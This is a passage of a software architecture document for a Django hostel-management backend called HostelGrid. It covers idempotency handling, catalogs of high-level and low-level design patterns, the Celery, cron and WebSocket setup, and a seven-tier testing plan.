            MW-->>Client: 422 Unprocessable Entity (IDEMPOTENCY_PAYLOAD_MISMATCH)
        end
    else Record exists & status == IN_PROGRESS (Concurrent Double-Tap!)
        MW-->>Client: 409 Conflict (IDEMPOTENCY_IN_FLIGHT, Retry-After: 1)
    else New Idempotency-Key
        MW->>Redis: SET idemp:{user_id}:{key} IN_PROGRESS NX EX 60
        MW->>DB: INSERT IdempotencyRecord(status='IN_PROGRESS', request_hash)
        MW->>View: Execute Service inside @transaction.atomic()
        alt Service Succeeds (2xx)
            View-->>MW: 200 OK / 201 Created + JSON payload
            MW->>DB: UPDATE IdempotencyRecord SET status='COMPLETED', response_status, response_body (24h TTL)
            MW->>Redis: DEL in-flight lock
            MW-->>Client: 200 OK / 201 Created (X-Idempotent-Replayed: false)
        else Unhandled 5xx / Transaction Rollback
            MW->>DB: DELETE IN_PROGRESS record (allows clean retry with same key)
            MW->>Redis: DEL in-flight lock
            MW-->>Client: 500 Internal Server Error
        end
    end
```

---

## 🏛️ 8. Complete High-Level Design (HLD) & Low-Level Design (LLD) Design Patterns Catalog

Understanding **Design Patterns** at both the **System Architecture level (HLD)** and **Code/Object level (LLD)** is the foundation of strong backend & system design engineering. Below is every HLD and LLD pattern implemented in HostelGrid:

### 8.1 High-Level Design (HLD) System Architecture Patterns

| # | HLD Pattern | Architectural Problem Solved | How HostelGrid Implements It |
| :--- | :--- | :--- | :--- |
| **1** | **Modular Monolith with Shared Service Layer** | Duplicating business rules between Mobile REST APIs and Web HTML Portals causes drift and security bugs. | 11 domain apps under `apps/`. Both `api_views.py` (DRF) and `portal_views.py` (HTMX/Templates) call the exact same `services/*_services.py` functions. |
| **2** | **Dual-Layer Multi-Tenancy (Shared DB + RLS)** | A single missing `.filter(property_id=...)` in ORM code could leak Hostel A's data to Hostel B (BOLA). | **Layer A**: `TenantScopedQuerysetMixin` in Python.<br/>**Layer B**: PostgreSQL 17 `FORCE ROW LEVEL SECURITY` using transaction-local `SET LOCAL app.current_property_id`. |
| **3** | **Local-First Delta Sync & Transactional Outbox** | Mobile apps in concrete buildings lose internet mid-operation; cloud webhooks/tasks must never fire if a DB transaction rolls back. | Flutter writes to local SQLite first and syncs via `/api/v1/sync/bootstrap/` & `/pull/`. Backend uses `transaction.on_commit(...)` so emails/events only fire after DB commit. |
| **4** | **Defense-in-Depth Security Gateway Pipeline** | Relying on a single firewall or auth check creates a single point of failure. | 7 concentric layers: Cloudflare Zero-Trust Tunnel $\rightarrow$ Nginx Rate/Size Proxy $\rightarrow$ CSP/CSRF $\rightarrow$ Hybrid Auth/Throttles $\rightarrow$ 3-Tier RBAC $\rightarrow$ Serializer Allowlists/`nh3` $\rightarrow$ Postgres RLS. |
| **5** | **Producer-Consumer Distributed Task Queue** | Heavy or scheduled jobs (nightly rent cycles, late fines, Geo-IP lookup, SMTP emails) block HTTP workers if run synchronously. | **Celery 5 + Celery Beat + Redis Message Broker** (isolated queues: `billing`, `notifications`, `security`, `sync`) + Django 6.0 `@task` contract. |
| **6** | **Real-Time Pub/Sub WebSocket Broadcasting** | Owners and Wardens viewing the Bed Matrix or Dashboard shouldn't have to manually refresh the page when a bed status or payment changes. | **Django Channels + `channels_redis`** pushes real-time JSON/HTMX events over `ws/properties/<property_id>/live/` whenever a Bed, Due, or Incident mutates. |
| **7** | **Cache-Aside with Versioned Generation Keys** | Deleting individual Redis cache keys across complex filters is error-prone and risks serving stale financial KPIs. | Each property maintains `hostelgrid:prop:{property_id}:v`. Writes increment `v` on commit (`INCR`), instantly invalidating all stale cached rollups in $O(1)$. |
| **8** | **Hybrid Stateful-Bound Token Architecture** | Pure stateless JWTs cannot be revoked when a phone is stolen; cookie sessions don't fit native mobile clients. | Web Portals use `__Host-` Redis cookies + CSRF; Mobile App uses 15-min JWTs bound to server-side `UserSession(sid)` and `CustomUser.token_version(sv)`. |

### 8.2 Low-Level Design (LLD) Object-Oriented & Domain Engineering Patterns

| # | LLD Pattern | Category | Code Location & Concrete Implementation in HostelGrid |
| :--- | :--- | :--- | :--- |
| **1** | **Service Layer & Unit of Work** | Domain / Enterprise | `apps/*/services/*_services.py` wraps multi-model writes (e.g., Bed Lock + Resident + Initial Due + AuditLog) inside a single `@transaction.atomic()` Unit of Work. |
| **2** | **Idempotent Receiver Pattern** | Resiliency / API | `apps/common/idempotency/` (`IdempotencyMiddleware` + `@idempotent_post`) deduplicates every `POST` request via `Idempotency-Key` and SHA-256 payload fingerprinting. |
| **3** | **State Pattern** | Behavioral (GoF) | `BedStatusPolicy` (`apps/rooms_beds/services/`) and `DueStatus` enforce valid state transitions (`available` $\leftrightarrow$ `hold` $\leftrightarrow$ `occupied` $\rightarrow$ `vacating` $\rightarrow$ `available`) and reject illegal jumps. |
| **4** | **Strategy Pattern** | Behavioral (GoF) | • **Billing Strategies** (`apps/dues_billing/services/`): `MonthlyCycleStrategy`, `DayWiseStayStrategy`, `PartPaymentSplitStrategy`, `CustomDueStrategy`.<br/>• **MFA Strategies** (`apps/authentication/services/`): `EmailOTPStrategy`, `TOTPStrategy`, `BackupCodeStrategy`.<br/>• **Compression Strategies**: `zstd` $\rightarrow$ `br` $\rightarrow$ `gzip`. |
| **5** | **Factory Pattern** | Creational (GoF) | `HostelProvisioningFactory` (`apps/super_admin/services/`) atomically provisions standalone `Property` + default `SharingConfig` + `HouseRule` presets + `WardenAssignment`. |
| **6** | **Chain of Responsibility** | Behavioral (GoF) | Django `MIDDLEWARE` stack + 3-Tier RBAC resolution chain (`UserPermissionOverride` $\rightarrow$ `RolePermission` $\rightarrow$ `TenantScopedQuerysetMixin`). |
| **7** | **Decorator / Guard Pattern** | Structural (GoF) | `@require_permission("dues", "discount")`, `@idempotent_post`, and `@ratelimit` decorate views/services with declarative security and idempotency guards. |
| **8** | **Cryptographic Envelope & Adapter** | Security / Structural | `apps/common/crypto/` separates `DEK`, `BIK`, and `AHK` via `HKDF-SHA256`, encrypts PII with `AES-256-GCM`, indexes blind hashes with `HMAC-SHA256`, and wraps hybrid payloads with `RSA-OAEP`. |
| **9** | **Tamper-Evident Hash-Chain Ledger** | Security / Audit | `AuditLog` (`apps/rbac/`) chains every event using `HMAC-SHA256(AHK, seq | ... | prev_hash)` serialized per property via PostgreSQL `pg_advisory_xact_lock`. |
| **10** | **Pessimistic Concurrency Lock** | Concurrency / DB | `Bed.objects.select_for_update(nowait=True)` during `admitResident` and `Due.objects.select_for_update()` during `recordPayment`, paired with `DecimalField(max_digits=12, decimal_places=2)` (zero float drift). |

---

## ⚙️ 9. Celery, Cron Jobs (`celery-beat`), Redis Message Broker & WebSockets (`channels`)

To ensure complete mastery over asynchronous distributed systems and real-time communication, HostelGrid implements **both** background task queues and real-time WebSockets over Redis:

1. **Celery + Redis Message Broker (`core/celery.py`)**:
   - **Broker**: `redis://localhost:6379/0` | **Result Backend**: `redis://localhost:6379/1`.
   - **Dedicated Queues**: `billing` (rent cycle & late fines), `notifications` (OTP & welcome emails), `security` (Geo-IP enrichment & anomaly alerts), `sync` (bulk SQLite delta processing).
   - **Reliability Controls**: `task_acks_late = True`, `task_reject_on_worker_lost = True`, exponential backoff with random jitter (`retry_backoff=True, max_retries=5`), and idempotency guards inside every task.
2. **Periodic Cron Jobs (`celery-beat`)**:
   - `00:15 IST Daily`: `generate_monthly_cycle_dues` — evaluates active residents whose `RentCycle` anniversary falls today and generates idempotent monthly dues.
   - `01:00 IST Daily`: `apply_daily_late_fines` — evaluates overdue dues past `grace_days` and assesses daily late fines.
   - `03:00 IST Daily`: `purge_expired_idempotency_and_otp_records` — cleans expired `IdempotencyRecord` (>24h) and `AuthOTPModel` rows.
3. **Real-Time WebSockets (`Django Channels` + `channels_redis`)**:
   - **Endpoint**: `ws/properties/<property_id>/live/` authenticated via `JWTWebSocketMiddleware` (mobile) or `SessionAuthMiddlewareStack` (web).
   - **Channel Group**: `property_live_<property_id>`.
   - **Live Events Broadcasted**: `bed.status_changed`, `resident.admitted`, `due.payment_recorded`, `incident.created`, immediately updating connected Owner and Warden dashboards in $< 50\text{ ms}$.

---

## 🧪 10. Comprehensive 7-Tier Testing & Evidence Verification Matrix

Every backend feature we implement is verified across **7 distinct testing disciplines**, with raw execution reports saved to `docs/evidence/backend/`:

| Tier | Testing Type | Tools Used | What We Verify & Evidence Captured |
| :--- | :--- | :--- | :--- |
| **1** | **Unit Testing** | `pytest`, `hypothesis` | Pure domain services (`RentCycle`, `BedStatusPolicy`, `UnpaidStayEvaluator`), `HKDF`/`AES-256-GCM`/`HMAC` blind index crypto round-trips, password complexity & history validators. |
| **2** | **Validation, Serialization & Compression Testing** | `pytest`, DRF `APIClient`, `zstandard`, `brotli`, `gzip` | Serializer allowlists (blocking mass assignment), `DecimalField` precision, Indian phone/UPI/Aadhaar validators, `nh3` XSS stripping, and `zstd`/`br`/`gzip` request unzipping & response compression ratios. |
| **3** | **Integration, Concurrency & Regression Testing** | `pytest-django` (`TransactionTestCase`) | Multi-threaded race conditions (`SELECT ... FOR UPDATE` on simultaneous bed booking & part-payment), **Universal `POST` Idempotency** (replay `200/201`, concurrent `409`, mutated payload `422`), and 9-table SQLite sync. |
| **4** | **Vulnerability & Security Breach Testing** | `pytest` BOLA Suite, `bandit`, `pip-audit`, `gitleaks`, `trivy` | 5-Role × 13-Module BOLA/IDOR cross-tenant penetration matrix, PostgreSQL RLS enforcement, JWT replay/revocation (`sid`/`sv`), MFA brute-force lockout, CSRF/XSS/SQLi probes, and SAST/container scans. |
| **5** | **Load & Performance Testing** | `Locust` / `pytest-benchmark` | Concurrent throughput under 50–100 virtual users, Redis versioned cache hit latency (`<5ms`), `zstd` vs uncompressed latency, and rate-limiter (`429 Too Many Requests`) burst verification. |
| **6** | **UI & Web Portal Testing** | `Playwright` (`pytest-playwright`) | Headless browser E2E flows + screenshots across Super Admin 2-Step MFA Portal, Owner Multi-Hostel HTMX Dashboard, Resident Portal, and Staff Portals. |
| **7** | **Manual & Mobile E2E Testing** | `curl`, Swagger/Redoc, `Maestro` | Interactive step-by-step `curl` / OpenAPI testing with correlation IDs (`X-Request-ID`, `Idempotency-Key`) and live Flutter mobile app E2E verification. |


